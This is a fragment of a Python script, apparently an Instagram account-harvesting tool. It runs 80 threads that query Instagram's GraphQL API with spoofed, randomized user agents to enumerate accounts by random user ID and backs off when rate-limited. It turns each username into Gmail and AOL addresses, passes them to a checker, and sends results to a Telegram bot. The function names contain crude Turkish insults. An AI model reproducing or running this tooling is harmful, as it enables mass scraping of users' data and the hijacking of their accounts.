        try: requests.get(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage?chat_id={CHAT_ID}&text={_caption}")
        except: pass

    def SIKERGECRIM_insta_scan():
        while True:
            try:
                rnd = str(random.randint(10000000, 999999999))
                user_agent = "Instagram 311.0.0.32.118 Android (" + ["23/6.0", "24/7.0", "25/7.1.1", "26/8.0", "27/8.1", "28/9.0"][random.randint(0, 5)] + "; " + str(random.randint(100, 1300)) + "dpi; " + str(random.randint(200, 2000)) + "x" + str(random.randint(200, 2000)) + "; " + ["SAMSUNG", "HUAWEI", "LGE/lge", "HTC", "ASUS", "ZTE", "ONEPLUS", "XIAOMI", "OPPO", "VIVO", "SONY", "REALME"][random.randint(0, 11)] + "; SM-T" + rnd + "; SM-T" + rnd + "; qcom; en_US; 545986"+str(random.randint(111,999))+")"
                
                user_id = random.randint(SIKERGECRIM_bbk, ATATURKSIKEN_id_range)
                
                lsd = ''.join(random.choice('azertyuiopmlkjhgfdsqwxcvbnAZERTYUIOPMLKJHGFDSQWXCVBN1234567890') for _ in range(16))
                headers = {
                    'accept': '*/*', 'accept-language': 'en,en-US;q=0.9', 'content-type': 'application/x-www-form-urlencoded',
                    'dnt': '1', 'origin': 'https://www.instagram.com', 'priority': 'u=1, i', 'referer': 'https://www.instagram.com/cristiano/following/',
                    'user-agent': user_agent, 'x-fb-friendly-name': 'PolarisUserHoverCardContentV2Query', 'x-fb-lsd': lsd,
                }
                data = {
                    'lsd': lsd, 'fb_api_caller_class': 'RelayModern', 'fb_api_req_friendly_name': 'PolarisUserHoverCardContentV2Query',
                    'variables': '{"userID":"'+str(user_id)+'","username":"cristiano"}', 'server_timestamps': 'true', 'doc_id': '7717269488336001',
                }

                response = requests.post('https://www.instagram.com/api/graphql', headers=headers, data=data, timeout=15)
                
                if response.status_code == 429:
                    time.sleep(random.uniform(5, 15))
                    continue
                    
                result = response.json()
                user = result.get('data', {}).get('user', {})
                if not user: continue
                
                username = user.get('username')
                if username:
                    ZARION_infoinsta[username] = user
                    rr = ZARION_infoinsta.get(username,{})
                    followers = rr.get('follower_count', 0)
                    if followers < 0: continue
                    
                    for email in [username + '@gmail.com', username + '@aol.com']: 
                        try: PURNA_SEKS_check(email)
                        except: pass
            except: 
                time.sleep(random.uniform(0.5, 1.5))

    for _ in range(80): Thread(target=SIKERGECRIM_insta_scan).start()

else:
    print("Yanlış seçim!"); exit()